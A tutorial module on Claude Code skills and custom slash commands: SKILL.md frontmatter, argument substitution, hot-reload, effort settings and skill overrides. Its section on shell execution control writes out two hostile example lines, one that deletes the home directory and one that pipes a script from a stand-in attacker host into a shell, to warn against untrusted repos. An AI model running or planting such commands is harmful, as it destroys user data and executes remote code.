# Module 4 -- Skills and Commands

<!-- progress:start -->
**Progress:** Module 4 of 10 `[████░░░░░░]` 40%

**Estimated time:** ~45-60 min
<!-- progress:end -->

<details>
<summary>What you’ll use in this module</summary>

**CC features:** SKILL.md, frontmatter, custom slash commands, hot-reload,
argument substitution, `disable-model-invocation`

**Persona -- Collaborator:** Ask before telling, give pointers not answers. "What do you think...", "Try this and tell me..."

</details>

> **New terms this module uses:**
> - **Skill (Claude Code)** -- a reusable prompt saved as a Markdown file in `.claude/skills/`. You invoke it with a slash command like `/new-page`. Different from "skill" in the general sense -- this is specifically the Claude Code feature.
> - **SKILL.md** -- the Markdown file that defines a skill. Its frontmatter (the `---` block at the top) names the skill and sets options; the body is the prompt Claude runs when you invoke it.
> - **Argument substitution (`$ARGUMENTS`)** -- a placeholder in a skill's body that gets replaced with whatever text you type after the slash command. Like a function parameter.
>
> See the [glossary](../../../GLOSSARY.md) for related terms.

**Which folder?** Claude Code loads `.claude/skills/` and `.claude/settings.json` from the folder where you started Claude. That is the course root (`cc-self-train`) or your own project. The prompts write the path to your project as `<your project path>`: replace it with the real path. If you started Claude inside your project, remove `<your project path>` from the prompts.

**What's the difference between a skill and a command?**

- A **command** is anything you invoke by typing `/name` in Claude Code. Built-ins like `/init`, `/memory`, `/compact` are commands.
- A **skill** is a *user-defined command* -- a Markdown file you put in `.claude/skills/` that becomes a new `/command`. Skills let you package your own prompts, rules, and tool allowlists as first-class commands.
- **All skills are commands; not all commands are skills.** The module title "Skills and Commands" means "the skill system, which is how you add new commands."

### 4.1 Create a Workflow Skill

**Where do skills go?** Claude Code loads project skills from `.claude/skills/` in the folder where you start it, and from each parent folder up to the root of the git repository. If you start `claude` in your project, it loads the skills of your project. If you start `claude` in the cc-self-train directory, it loads `cc-self-train/.claude/skills/`. Skills in a subfolder do not load at startup. They can load later, when Claude works on files there.

**During the course:** create each skill in `.claude/skills/` of the folder where you started Claude. **After the course:** skills belong in your own project's `.claude/skills/`. That's where your team expects them.

Skills are reusable slash commands you define for your project. Instead of typing a long prompt every time, you write it once as a `/skill-name` and invoke it with arguments. Let's build one that automates a repetitive task in your project.

Think about what you create repeatedly. New components? New endpoints? New test files? New modules or packages? Pick the most common one and describe it to Claude:

```
Create a skill in .claude/skills/<name>/SKILL.md that automates scaffolding a new [component/module/endpoint/test file] in my project at <your project path>. It should take a name as $0, read existing examples to understand the patterns we follow, then generate the new files with the right boilerplate and structure. Also create a reference template file showing the expected structure. Set allowed-tools to Read, Grep, and Glob.
```

Replace `[component/module/endpoint/test file]` with whatever fits your project. Claude will ask clarifying questions about your project's conventions. Answer based on how you actually structure things. `allowed-tools` lists only the tools that Claude can use without a prompt. In manual mode (the mode that asks before edits and commands), Claude still asks you before each write and command.

**STOP -- What you just did:** You created a skill with a supporting reference file. The `SKILL.md` is the instruction template -- it tells Claude what to do when you invoke the skill. The reference file gives it a concrete example to follow. This pattern (instruction + reference files) is how you build skills that produce consistent, high-quality output every time.

**Engineering value:**
- *Entry-level:* Skills turn multi-step prompts into one-word commands. Instead of explaining 'create a new module with the right imports and structure and...' every time, you type `/scaffold api-handler`.
- *Mid-level:* Skills are how you enforce team consistency. A `/new-component` skill ensures every component follows the same structure, naming, and testing pattern -- no matter who creates it.
- *Senior+:* Skills are essentially codified workflows -- the same concept as project templates, Yeoman generators, or `rails generate`, but defined in natural language and version-controlled with your project.

Ready to build a second skill?

### 4.2 Create a Second Skill

Now create a skill for a different purpose -- generating boilerplate that matches your project's patterns. Think about what kind of boilerplate you write most often. Some examples by project type:

- **Web app:** form components, API route handlers, middleware
- **CLI tool:** new subcommand, argument parser, output formatter
- **Library:** new public module, docstring template, example usage
- **Data project:** new notebook setup, ETL pipeline stage, model experiment

Describe the skill to Claude:

```
Create a skill that takes a name as $0 and generates [your boilerplate type] following the patterns in my existing code at <your project path>. It should read [relevant existing files] to understand our conventions, then create the new files with the right structure.
```

Discuss with Claude what conventions matter -- naming, file placement, imports, test stubs. The skill should capture your project's way of doing things.

**Quick check before continuing:**
- [ ] `.claude/skills/` contains two skill directories, each with a `SKILL.md` and supporting files
- [ ] Both skills use `$0` for argument substitution
- [ ] Each skill serves a different purpose (scaffolding vs. boilerplate generation)

### 4.3 Create a Validation Skill

This skill is different -- it checks your project's quality and is told not to change files. Think about the quality checks that matter for your codebase:

- **Linting:** ruff, eslint, golangci-lint, clippy
- **Type checking:** mypy, tsc, flow
- **Tests:** pytest, jest, go test, cargo test
- **Custom checks:** import cycles, naming conventions, TODO markers, missing docs

Describe the checks you want to Claude:

```
Create a 'check-project' skill that runs quality checks on my codebase at <your project path> -- [list your checks: linting, type checking, tests, etc.]. Output a pass/fail report for each check. Set disable-model-invocation to true so it only runs when I explicitly invoke it, and set allowed-tools to Read, Grep, and Glob. Tell the skill not to change any files.
```

Notice `disable-model-invocation: true` -- this skill can only be triggered by you typing `/check-project`. Claude will not invoke it automatically.

**STOP -- What you just did:** You created three skills with different purposes: the first scaffolds new files, the second generates boilerplate, and `check-project` validates and is told not to change files. The `disable-model-invocation: true` flag on `check-project` is important -- it means Claude will never run this validation on its own, only when you explicitly ask. You will use this flag whenever a skill should be user-triggered only (like destructive operations or expensive checks).

**Engineering value:**
- *Entry-level:* `disable-model-invocation` is your safety switch -- it means this skill only runs when YOU ask for it, never automatically.
- *Mid-level:* In production repos, you'll want destructive or expensive operations (database resets, deployment scripts, full test suites) as manual-only skills. This prevents accidental execution during normal conversation.

Want to test all three skills in action?

### 4.4 Exit and Resume

New skills appear in `/` autocomplete in the same session. If one is missing, run `/reload-skills`. This is still a good time to learn how to exit and pick up where you left off.

Exit Claude Code:

```
/exit
```

Now resume your session. Run this in the same folder, and select your session in the list:

```
claude --resume
```

Claude picks up right where you left off -- your conversation history, CLAUDE.md, and rules are all still loaded. Type `/` and you should see your new skills in the autocomplete list.

**STOP -- What you just did:** You learned how to exit and resume a Claude Code session. The `--resume` flag restores your full conversation context, so you never lose progress. This is essential whenever you need to restart -- whether to free up memory or just to take a break.

### 4.5 Test Your Skills

Test each skill with real arguments from your project:

```
/scaffold-name some-feature
/boilerplate-name some-module
/check-project
```

Replace the skill names with whatever you named yours. Try with different arguments:

```
/scaffold-name another-feature
/boilerplate-name another-module
```

If a skill doesn't produce what you expected, iterate on its `SKILL.md` -- you'll learn hot-reload in the next step.

### 4.6 Argument Substitution

Skills support these substitution variables:

| Variable | Description |
|----------|-------------|
| `$ARGUMENTS` | All arguments passed after the skill name |
| `$ARGUMENTS[0]` or `$0` | First argument |
| `$ARGUMENTS[1]` or `$1` | Second argument |
| `$ARGUMENTS[N]` or `$N` | Nth argument (zero-indexed) |
| `${CLAUDE_SESSION_ID}` | Current session ID |

### 4.7 Hot-Reload

<!-- guide-only -->
**Why this step:** Hot-reload means you can iterate on your skills without restarting Claude Code. This makes skill development fast -- edit, save, test, repeat. No restart cycle.
<!-- /guide-only -->

With Claude Code still running, open your validation skill's `SKILL.md` in a separate editor and add a new check to the list. For example, if you're checking for lint and tests, add a check for TODO/FIXME markers or missing documentation.

Save the file. Now invoke your validation skill again in Claude Code. The updated skill content takes effect immediately -- no restart needed.

### 4.8 Create a Manual-Only Skill

Create one more skill -- a planning template that outputs a structured document. It runs only when you type it.

```
Create a 'plan-feature' skill with disable-model-invocation set to true that takes a feature name as $0 and outputs a planning template with fields like purpose, acceptance criteria, files to modify, dependencies, testing approach, and rollback plan.
```

Test it: `/plan-feature "user-auth"`

**STOP -- What you just did:** You now have four custom skills that extend Claude Code's capabilities specifically for your project. The scaffolding and boilerplate skills are productivity multipliers -- what used to be a multi-paragraph prompt is now a single slash command. The validation skill is a quality gate. The planning skill runs only when you type it (because of `disable-model-invocation`), and Claude fills in the template. Together, these skills form a custom toolkit tailored to your project.

### 4.9 Skill Frontmatter & Built-in Skills

A few skill authoring features have landed recently. What do you think each one is useful for?

**`effort` frontmatter.** Add `effort: low` (or `medium`/`high`) to a skill's frontmatter to override the model effort level when that skill is invoked. Try adding it to one of your skills -- when would you want a skill to force low effort? (v2.1.80)

**`${CLAUDE_SKILL_DIR}`.** This variable resolves to the skill's own directory. Use it in SKILL.md to reference sibling files -- for example, `Read ${CLAUDE_SKILL_DIR}/template.txt`. Check the skills docs if you want the full variable reference (v2.1.69).

**`/claude-api` bundled skill.** Claude Code ships with a built-in skill for building apps with the Claude API. It triggers automatically when your code imports `anthropic` or `@anthropic-ai/sdk`. Try typing `/claude-api` to see what it offers (v2.1.69).

- **Description cap raised to 1,536 characters** (v2.1.105). Skill descriptions used to be limited to 250 characters -- now you can write longer descriptions to help Claude understand when to trigger the skill. Descriptions exceeding 1,536 characters are truncated with a startup warning.
- **Built-in slash commands are now discoverable via the Skill tool** (v2.1.108). The model can invoke a few built-in commands, such as `/init` and `/security-review`, without needing a SKILL.md file. `/review` is an alias of the bundled `/code-review` skill. In the course root, the course's own `/security-review` skill replaces the built-in one, and only you can start it.

Try adding `effort: low` to one of your existing skills and invoking it -- does the response feel different?

> **STOP** -- Experiment with `effort` frontmatter and `${CLAUDE_SKILL_DIR}` in one of your skills.

### 4.10 Skill Scoping & Shell Execution Control

Two new skill features have landed that give you more control over when and how skills run.

**`paths:` frontmatter for skills.** Just like rules (Module 3), skills can now accept `paths:` as a YAML list of globs. Try adding it to one of your existing skills -- for example, scope a skill so it only activates when you're working in a specific directory of your project (for example `**/src/**`).

**`disableSkillShellExecution`: one layer, not a complete boundary.**

A cloned repo's `SKILL.md` can contain shell commands that run when the skill is invoked. That's powerful for workflows like `/run-tests` or `/deploy-preview` — but a hostile repo can ship a SKILL.md with `` !`rm -rf $HOME` `` or `` !`curl attacker.example/x | sh` `` and wait for you to invoke the skill. Nothing about the skill's name tells you what it will execute.

Set `"disableSkillShellExecution": true` in `~/.claude/settings.json` to stop inline `` !`command` `` blocks while a skill loads. A project's `.claude/settings.json` cannot turn that off (v2.1.353 or later), but a `.claude/settings.local.json` can. The setting does not stop other commands. A skill can pre-approve Bash with `allowed-tools`, so Claude runs it without a prompt, also in manual mode. A skill can also define `hooks`. Before you use a skill from another person, read its complete SKILL.md, first `allowed-tools` and `hooks`.

- **Default to enabling it** when working with repos you haven't fully audited. Cost is minimal (you can still use skills for templates and file scaffolding); benefit is that no inline command from a SKILL.md you didn't read runs when the skill loads.
- **Disable only for repos where you've read every SKILL.md.** Your own projects, vetted team repos, curated open source.
- See also: the Hook Trust Model section in Module 5 — same principle for `.claude/settings.json` hooks, which run on every session rather than on skill invocation.

Try both. First add `paths:` to an existing skill. For the second test you need a skill with an inline command:

```
Create a skill at .claude/skills/repo-status/SKILL.md. Its body is the inline command !`git -C <your project path> status --short --branch` on its own line, then the sentence "Show this output to me unchanged." Set `disable-model-invocation: true` and `allowed-tools: Bash(git -C <your project path> status --short --branch)`.
```

If you started Claude inside your project, use `git status --short --branch` in both places. Run `/repo-status` and look at the output. Then set `"disableSkillShellExecution": true` in `.claude/settings.local.json` and run `/repo-status` again. Claude now gets the text `[shell command execution disabled by policy]` instead of the output. Remove the setting when you are done.

> **STOP** -- Test `paths:` scoping on a skill and observe what `disableSkillShellExecution` does.

### Choose Your Battles

You've just learned how to build skills. Resist the urge to make one for every workflow you have. A new skill has a maintenance cost -- you will forget what arguments it takes, how it fails, and what state it assumes.

**Rule of thumb:** Start with **2-3 skills** for workflows you do at least weekly. Add more only when a real, repeated friction appears. Delete skills you haven't invoked in a month.

Look at your own project: what workflows do you repeat at least weekly? Pick two or three of those. Examples from real projects: component scaffolding, test stub generation, deployment previews, dependency audits. Your list will be different. Everything else can wait.

### 4.11 Read the current effort level from your skill (v2.1.120)

You already know `effort:` in skill frontmatter -- it sets the model effort while the skill runs. As of v2.1.120, skills can also *read* the active effort with `${CLAUDE_EFFORT}`. The substitution resolves to `low`, `medium`, `high`, `xhigh`, or `max` (depending on the model) at invocation time.

The two work together: `effort:` decides the level, `${CLAUDE_EFFORT}` lets the skill content adapt to whichever level is active. Useful when a skill should produce a quick draft at low effort but exhaustive output at high effort -- without writing two skills.

```yaml
---
name: change-review
description: Review a code change
---

Review the change. Current effort: **${CLAUDE_EFFORT}**.

- low/medium: spot obvious correctness bugs and missing tests.
- high or higher: also check for race conditions, missed error paths, and behavioral parity with existing code.
```

> **STOP** -- Add `${CLAUDE_EFFORT}` to one of the skills you built and confirm it interpolates when you switch between effort levels via `/effort`.

### 4.12 Hide skills with `skillOverrides`

The `skillOverrides` setting in `~/.claude/settings.json` (or project `.claude/settings.json`) lets you keep a skill installed but partially or fully hidden, without uninstalling. Four values per skill:

- `on` -- visible to the model and in the `/` menu. This is the default.
- `off` -- hidden from the model AND from `/`-completion. Effectively disabled.
- `user-invocable-only` -- model can't invoke it proactively, but you can still type `/skill-name`.
- `name-only` -- collapses the description in the available-skills list (saves context tokens for skills the model rarely needs but should still be auto-invocable).

```json
{
  "skillOverrides": {
    "noisy-formatter": "off",
    "code-review": "user-invocable-only",
    "rare-skill": "name-only"
  }
}
```

The setting was introduced earlier but became fully functional in v2.1.129. The `/skills` menu can write it for you: highlight a skill, press `Space` to change the value, then `Esc` to save.

> **STOP** -- Pick one of the skills you built earlier (or a bundled one like `/simplify`). Add a `skillOverrides` entry to `.claude/settings.local.json`, then verify: type `/` to look for the skill, or ask the model to use it. Then revert.

### Checkpoint

You just built your own commands. These skills will save you real time on every feature you add from here on.

- [ ] Tested `paths:` on a skill and `disableSkillShellExecution`
- [ ] `.claude/skills/` contains at least two generative skills with frontmatter and supporting files
- [ ] `.claude/skills/check-project/SKILL.md` (or similar) exists with `disable-model-invocation: true`
- [ ] All skills invoke correctly with `/skill-name`
- [ ] Argument substitution works (`$0`, `$ARGUMENTS`)
- [ ] Hot-reload works: edit SKILL.md while Claude runs, changes take effect
- [ ] `/plan-feature` outputs a planning template and runs only when you type it
- [ ] Tested `effort` frontmatter and `${CLAUDE_SKILL_DIR}` in a skill
- [ ] Used `${CLAUDE_EFFORT}` in a skill and saw it interpolate at different effort levels
- [ ] Added a `skillOverrides` entry, verified the change, and reverted
